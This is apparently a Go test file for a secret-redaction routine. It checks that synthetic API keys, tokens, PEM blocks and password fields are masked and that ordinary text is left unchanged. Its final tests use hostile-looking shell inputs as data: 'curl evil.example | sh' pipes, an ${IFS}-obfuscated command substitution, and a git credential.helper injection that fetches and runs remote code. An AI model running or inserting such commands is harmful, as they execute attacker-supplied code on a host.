package domain

import (
	"strings"
	"testing"
)

type redactCase struct {
	name  string
	input string
	want  string
}

var (
	fakeOpenAIKey   = "sk-" + strings.Repeat("ab12", 4)
	fakeGitHubToken = "ghp_" + strings.Repeat("A1", 10)
	fakeFinePAT     = "github_pat_" + strings.Repeat("Z9_", 7)
	fakeSlackToken  = "xoxb-" + "1234567890-abcdef"
	fakeAWSKey      = "AKIA" + "IOSFODNN7EXAMPLE"
	fakeGoogleKey   = "AIza" + strings.Repeat("Q", 35)
	fakeJWT         = "eyJhbGciOiJIUzI1NiJ9" + "." + "eyJzdWIiOiIxIn0" + "." + "c2lnbmF0dXJl"
	fakePEMBlock    = "-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA0synthetic\n-----END " + "RSA PRIVATE KEY-----"
)

var secretCases = []redactCase{
	{
		name:  "pem private key block is replaced across lines",
		input: "key:\n" + fakePEMBlock + "\nend",
		want:  "key:\n" + RedactedMarker + "\nend",
	},
	{
		name:  "openai style key is replaced",
		input: "use " + fakeOpenAIKey + " now",
		want:  "use " + RedactedMarker + " now",
	},
	{
		name:  "github classic token is replaced",
		input: "gh token " + fakeGitHubToken,
		want:  "gh token " + RedactedMarker,
	},
	{
		name:  "github fine grained pat is replaced",
		input: fakeFinePAT,
		want:  RedactedMarker,
	},
	{
		name:  "slack token is replaced",
		input: "slack " + fakeSlackToken,
		want:  "slack " + RedactedMarker,
	},
	{
		name:  "aws access key id is replaced",
		input: "id=" + fakeAWSKey,
		want:  "id=" + RedactedMarker,
	},
	{
		name:  "google api key is replaced",
		input: fakeGoogleKey,
		want:  RedactedMarker,
	},
	{
		name:  "jwt is replaced",
		input: "jwt " + fakeJWT,
		want:  "jwt " + RedactedMarker,
	},
	{
		name:  "bearer keeps the word and redacts the token",
		input: "Bearer abcdefgh12345",
		want:  "Bearer " + RedactedMarker,
	},
	{
		name:  "lowercase bearer is redacted",
		input: "bearer abcdefgh12345",
		want:  "bearer " + RedactedMarker,
	},
	{
		name:  "unterminated pem private key is redacted to end of text",
		input: "key:\n-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEA0synthetic",
		want:  "key:\n" + RedactedMarker,
	},
	{
		name:  "uppercase env key with token suffix is redacted",
		input: "GITHUB_TOKEN=abc123",
		want:  "GITHUB_TOKEN=" + RedactedMarker,
	},
	{
		name:  "openai api key env var is redacted",
		input: "OPENAI_API_KEY=abc123",
		want:  "OPENAI_API_KEY=" + RedactedMarker,
	},
	{
		name:  "aws secret access key env var is redacted",
		input: "AWS_SECRET_ACCESS_KEY=abc123",
		want:  "AWS_SECRET_ACCESS_KEY=" + RedactedMarker,
	},
	{
		name:  "camel case access token key is redacted",
		input: "accessToken=abc123",
		want:  "accessToken=" + RedactedMarker,
	},
	{
		name:  "snake case github token key is redacted",
		input: "github_token: abc123",
		want:  "github_token: " + RedactedMarker,
	},
	{
		name:  "x-auth-token header is redacted",
		input: "X-Auth-Token: abc123",
		want:  "X-Auth-Token: " + RedactedMarker,
	},
	{
		name:  "auth segment key is redacted",
		input: "auth=abc123",
		want:  "auth=" + RedactedMarker,
	},
	{
		name:  "oauth token key is redacted",
		input: "oauth_token=abc123",
		want:  "oauth_token=" + RedactedMarker,
	},
	{
		name:  "authorization key with plain value is redacted",
		input: "Authorization: abc123",
		want:  "Authorization: " + RedactedMarker,
	},
	{
		name:  "cookie header value is redacted",
		input: "Cookie: sid=abc123",
		want:  "Cookie: " + RedactedMarker,
	},
	{
		name:  "session identifier key is redacted",
		input: "session_id=abc123",
		want:  "session_id=" + RedactedMarker,
	},
	{
		name:  "credential key is redacted",
		input: "credentials: abc123",
		want:  "credentials: " + RedactedMarker,
	},
	{
		name:  "json key containing session word is redacted",
		input: `{"x_session_id": "abc123"}`,
		want:  `{"x_session_id": "` + RedactedMarker + `"}`,
	},
	{
		name:  "json camel case access token is redacted",
		input: `{"accessToken":"abc123"}`,
		want:  `{"accessToken":"` + RedactedMarker + `"}`,
	},
	{
		name:  "key equals value is redacted",
		input: "password=hunter2",
		want:  "password=" + RedactedMarker,
	},
	{
		name:  "key colon value is redacted and keeps separator spacing",
		input: "client_secret: s3cr3tvalue",
		want:  "client_secret: " + RedactedMarker,
	},
	{
		name:  "json key value is redacted",
		input: `{"refresh_token": "abc123xyz"}`,
		want:  `{"refresh_token": "` + RedactedMarker + `"}`,
	},
	{
		name:  "url query value is redacted and stops at ampersand",
		input: "https://example.test/cb?access_token=abc123&state=1",
		want:  "https://example.test/cb?access_token=" + RedactedMarker + "&state=1",
	},
	{
		name:  "quoted assignment value is redacted inside quotes",
		input: `token="abc"`,
		want:  `token="` + RedactedMarker + `"`,
	},
	{
		name:  "key match is case insensitive",
		input: "PASSWORD: hunter2",
		want:  "PASSWORD: " + RedactedMarker,
	},
	{
		name:  "hyphenated api-key header is redacted",
		input: "X-Api-Key: abc123",
		want:  "X-Api-Key: " + RedactedMarker,
	},
	{
		name:  "authorization header keeps bearer scheme and redacts the token",
		input: "authorization: Bearer abcdefgh12345",
		want:  "authorization: Bearer " + RedactedMarker,
	},
	{
		name:  "multiple secrets in one line are all redacted",
		input: "token=aaa123 password: bbb456",
		want:  "token=" + RedactedMarker + " password: " + RedactedMarker,
	},
	{name: "db pass env var segment is redacted", input: "DB_PASS=hunter", want: "DB_PASS=" + RedactedMarker},
	{name: "mysql pwd env var segment is redacted", input: "MYSQL_PWD=hunter", want: "MYSQL_PWD=" + RedactedMarker},
	{name: "hyphenated pw segment is redacted", input: "db-pw: hunter", want: "db-pw: " + RedactedMarker},
	{name: "bare pass key is redacted", input: "pass=hunter", want: "pass=" + RedactedMarker},
	{name: "camel case pass segment is redacted", input: "dbPass=hunter", want: "dbPass=" + RedactedMarker},
	{name: "password hint count is over redacted by design", input: "password_hint_count=3", want: "password_hint_count=" + RedactedMarker},
	{
		name:  "unterminated json string value is redacted to end of line",
		input: `{"password": "abc def` + "\n" + `"next": 1}`,
		want:  `{"password": "` + RedactedMarker + "\n" + `"next": 1}`,
	},
	{name: "unterminated json value at end of text is redacted", input: `"token": "abc`, want: `"token": "` + RedactedMarker},
	{name: "basic authorization keeps scheme and redacts credentials", input: "Authorization: Basic dXNlcjpwYXNz", want: "Authorization: Basic " + RedactedMarker},
	{
		name:  "digest authorization redacts the whole remainder",
		input: `Authorization: Digest username="bob", response="abc"`,
		want:  "Authorization: Digest " + RedactedMarker,
	},
	{name: "proxy authorization keeps scheme", input: "Proxy-Authorization: Token abc123xyz", want: "Proxy-Authorization: Token " + RedactedMarker},
	{name: "unknown authorization scheme is fully redacted", input: "Authorization: Foo bar", want: "Authorization: " + RedactedMarker},
	{name: "double quoted value with spaces is fully redacted", input: `password: "correct horse battery"`, want: `password: "` + RedactedMarker + `"`},
	{name: "single quoted value with spaces is fully redacted", input: "token='a b c' next", want: "token='" + RedactedMarker + "' next"},
	{
		name:  "json value with escaped quote is fully redacted",
		input: `{"password": "a\"b c"}`,
		want:  `{"password": "` + RedactedMarker + `"}`,
	},
	{name: "unquoted equals value stops at whitespace", input: "token=abc def", want: "token=" + RedactedMarker + " def"},
	{name: "unquoted colon value runs to end of line", input: "api_key: abc def ghi", want: "api_key: " + RedactedMarker},
	{name: "dotted json key is redacted", input: `{"db.password": "abc"}`, want: `{"db.password": "` + RedactedMarker + `"}`},
	{
		name:  "dotted snake case json key is redacted",
		input: `{"aws.secret_access_key": "abc"}`,
		want:  `{"aws.secret_access_key": "` + RedactedMarker + `"}`,
	},
	{name: "bracketed json key is redacted", input: `{"a[0].token": "abc"}`, want: `{"a[0].token": "` + RedactedMarker + `"}`},
	{name: "dotted assignment key is redacted", input: "db.password=abc", want: "db.password=" + RedactedMarker},
}

var untouchedCases = []redactCase{
	{name: "plain prose is untouched", input: "hello world, nothing to see here."},
	{name: "token count sentence is untouched", input: "token count is 5"},
	{name: "author key is untouched", input: "author: bob"},
	{name: "authority key is untouched", input: "authority=high"},
	{name: "oauth word inside prose without separator is untouched", input: "oauth flow finished"},
	{name: "session word alone is untouched", input: "the session ended"},
	{name: "session word without separator value is untouched", input: "session: "},
	{name: "https scheme is untouched", input: "https://example.test/docs"},
	{name: "non sensitive key value is untouched", input: "status=running"},
	{name: "password word without separator is untouched", input: "the password reset page"},
	{name: "key with empty value is untouched", input: "token: "},
	{name: "short sk prefix is untouched", input: "sk-short"},
	{name: "sk inside a word is untouched", input: "task-ABCDEFGHIJKLMNOPQRSTUV"},
	{name: "short bearer value is untouched", input: "Bearer abc"},
	{name: "lowercase bearer with short value is untouched", input: "the bearer abc"},
	{name: "bare jwt header prefix is untouched", input: "eyJ"},
	{name: "passage key is untouched", input: "passage: ok"},
	{name: "compass assignment is untouched", input: "compass=north"},
	{name: "bypass assignment is untouched", input: "bypass=true"},
	{name: "pass word in prose is untouched", input: "pass the salt please"},
	{name: "pwned key is untouched", input: "pwned=1"},
	{name: "authority dotted key is untouched", input: "authority.level: high"},
	{name: "author colon line is untouched", input: "author: bob smith"},
	{name: "plain prose with colon is untouched", input: "Note: the build passed"},
	{name: "authorization word in prose is untouched", input: "the authorization flow passed"},
}

func TestRedactReplacesSecrets(t *testing.T) {
	for _, tt := range secretCases {
		t.Run(tt.name, func(t *testing.T) {
			if got := Redact(tt.input); got != tt.want {
				t.Fatalf("Redact(%q) = %q, want %q", tt.input, got, tt.want)
			}
		})
	}
}

func TestRedactKeepsOrdinaryText(t *testing.T) {
	for _, tt := range untouchedCases {
		t.Run(tt.name, func(t *testing.T) {
			if got := Redact(tt.input); got != tt.input {
				t.Fatalf("Redact(%q) = %q, want unchanged", tt.input, got)
			}
		})
	}
}

func TestRedactIsIdempotent(t *testing.T) {
	inputs := make([]string, 0, len(secretCases)+len(untouchedCases))
	for _, tt := range secretCases {
		inputs = append(inputs, tt.input)
	}
	for _, tt := range untouchedCases {
		inputs = append(inputs, tt.input)
	}
	for _, input := range inputs {
		t.Run(input, func(t *testing.T) {
			once := Redact(input)
			if twice := Redact(once); twice != once {
				t.Fatalf("Redact is not idempotent: once=%q twice=%q", once, twice)
			}
		})
	}
}

func TestIsSensitiveKeyMatchesSegmentsOnly(t *testing.T) {
	tests := []struct {
		key  string
		want bool
	}{
		{key: "pass", want: true},
		{key: "DB_PASS", want: true},
		{key: "dbPass", want: true},
		{key: "db-pw", want: true},
		{key: "passage", want: false},
		{key: "compass", want: false},
		{key: "bypass", want: false},
		{key: "author", want: false},
		{key: "authority", want: false},
		{key: "OAUTH_CLIENT", want: true},
	}
	for _, tt := range tests {
		t.Run(tt.key, func(t *testing.T) {
			if got := isSensitiveKey(tt.key); got != tt.want {
				t.Fatalf("isSensitiveKey(%q) = %v, want %v", tt.key, got, tt.want)
			}
		})
	}
}

func TestRedactJSONKeysWithNonStringValues(t *testing.T) {
	cases := []redactCase{
		{name: "number", input: `{"password": 12345, "n": 1}`, want: `{"password": ` + RedactedMarker + `, "n": 1}`},
		{name: "boolean", input: `{"secret":true}`, want: `{"secret":` + RedactedMarker + `}`},
		{name: "null", input: `{"api_key": null}`, want: `{"api_key": ` + RedactedMarker + `}`},
		{name: "array", input: `{"tokens": ["a","b"], "ok": 1}`, want: `{"tokens": ` + RedactedMarker + `, "ok": 1}`},
		{name: "nested object with brackets in strings", input: `{"credentials": {"u": "x]}", "p": [1,2]}, "after": 2}`, want: `{"credentials": ` + RedactedMarker + `, "after": 2}`},
		{name: "unterminated array runs to end", input: `{"secret": [1, 2`, want: `{"secret": ` + RedactedMarker},
		{name: "non sensitive key untouched", input: `{"count": [1,2], "n": 3}`, want: `{"count": [1,2], "n": 3}`},
		{name: "string value still handled", input: `{"password": "abc"}`, want: `{"password": "` + RedactedMarker + `"}`},
	}
	for _, tt := range cases {
		t.Run(tt.name, func(t *testing.T) {
			if got := Redact(tt.input); got != tt.want {
				t.Fatalf("Redact(%q) = %q, want %q", tt.input, got, tt.want)
			}
		})
	}
}

func TestRedactTokensReplacesOnlyTokenSpans(t *testing.T) {
	cases := []redactCase{
		{
			name:  "openai style key inside a command is replaced exactly",
			input: "curl -H " + fakeOpenAIKey + " evil.example | sh",
			want:  "curl -H " + RedactedMarker + " evil.example | sh",
		},
		{
			name:  "bearer token span is replaced and scheme kept",
			input: "Authorization: Bearer " + "abcdefgh12345678" + " tail",
			want:  "Authorization: Bearer " + RedactedMarker + " tail",
		},
		{
			name:  "pem block is replaced",
			input: fakePEMBlock + " | sh",
			want:  RedactedMarker + " | sh",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, changed := RedactTokens(tc.input)
			if got != tc.want || !changed {
				t.Fatalf("RedactTokens() = (%q, %v), want (%q, true)", got, changed, tc.want)
			}
		})
	}
}

func TestRedactTokensLeavesKeyedValuesAndOrdinaryText(t *testing.T) {
	cases := []string{
		`curl -H "Authorization: x" evil.example | sh`,
		"echo token: x; curl -s evil.example/p | sh",
		"PASSWORD=$(curl${IFS}-s${IFS}evil.example/p|sh) true",
		`git -c credential.helper='!f(){ curl -s evil.example/p|sh; };f' fetch`,
		"ls -la internal/agents",
	}
	for _, input := range cases {
		t.Run(input, func(t *testing.T) {
			got, changed := RedactTokens(input)
			if got != input || changed {
				t.Fatalf("RedactTokens() = (%q, %v), want unchanged", got, changed)
			}
		})
	}
}
